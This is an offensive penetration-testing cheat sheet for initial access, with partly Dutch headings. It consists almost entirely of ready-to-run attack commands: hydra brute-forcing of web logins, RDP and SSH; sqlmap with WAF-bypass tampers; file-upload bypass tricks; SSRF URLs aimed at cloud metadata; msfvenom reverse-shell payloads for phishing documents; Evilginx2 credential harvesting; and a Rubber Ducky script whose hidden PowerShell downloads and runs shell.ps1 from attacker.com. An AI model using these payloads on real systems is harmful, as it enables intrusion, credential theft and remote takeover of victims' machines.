# Initial Access - Fase 2

## Web Application Attacks

### Authentication Bypass
```bash
# Default credentials check
hydra -L users.txt -P /usr/share/seclists/Passwords/Default-Credentials/default-passwords.txt target.com http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"

# Brute force met rate limiting bypass
hydra -L users.txt -P passwords.txt -t 1 -W 3 target.com http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"
```

### SQL Injection
```bash
# SQLMap basic
sqlmap -u "https://target.com/page?id=1" --batch --dbs

# With authentication
sqlmap -u "https://target.com/page?id=1" --cookie="session=abc123" --batch --dbs

# POST data
sqlmap -u "https://target.com/search" --data="query=test" --batch --dbs

# WAF bypass
sqlmap -u "https://target.com/page?id=1" --tamper=space2comment,between --random-agent
```

### File Upload Vulnerabilities
```bash
# Test extensions
.php, .php5, .phtml, .phar
.asp, .aspx, .ashx
.jsp, .jspx

# Bypass techniques
- Double extension: file.php.jpg
- Null byte: file.php%00.jpg
- Case variation: file.pHp
- Content-Type manipulation
```

### Server-Side Request Forgery (SSRF)
```bash
# Internal network scanning
http://target.com/fetch?url=http://127.0.0.1:22
http://target.com/fetch?url=http://169.254.169.254/latest/meta-data/

# Cloud metadata endpoints
AWS: http://169.254.169.254/latest/meta-data/
GCP: http://metadata.google.internal/computeMetadata/v1/
Azure: http://169.254.169.254/metadata/instance
```

## Network Service Exploitation

### SMB (445)
```bash
# Enumerate shares
smbclient -L //target.com -N
crackmapexec smb target.com -u '' -p '' --shares

# Check for vulnerabilities
nmap --script smb-vuln* -p 445 target.com

# EternalBlue check
nmap --script smb-vuln-ms17-010 -p 445 target.com
```

### RDP (3389)
```bash
# Brute force
hydra -L users.txt -P passwords.txt rdp://target.com

# BlueKeep check
nmap --script rdp-vuln-ms12-020 -p 3389 target.com
```

### SSH (22)
```bash
# User enumeration (CVE-2018-15473)
python3 ssh-user-enum.py --userlist users.txt target.com

# Brute force
hydra -L users.txt -P passwords.txt ssh://target.com -t 4
```

## Phishing (Social Engineering)

### Email Payloads
```bash
# Macro-enabled document
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=attacker.com LPORT=443 -f vba-psh

# HTA payload
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=attacker.com LPORT=443 -f hta-psh
```

### Infrastructure Setup
```bash
# GoPhish setup
./gophish

# Evilginx2 voor credential harvesting
evilginx2 -p phishlets/
```

## Physical Access

### USB Attacks
```bash
# Rubber Ducky payload - reverse shell
DELAY 1000
GUI r
DELAY 500
STRING powershell -w hidden -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/shell.ps1')"
ENTER
```

### WiFi Attacks
```bash
# Evil Twin
airmon-ng start wlan0
airodump-ng wlan0mon
airbase-ng -e "Corporate-WiFi" -c 6 wlan0mon
```
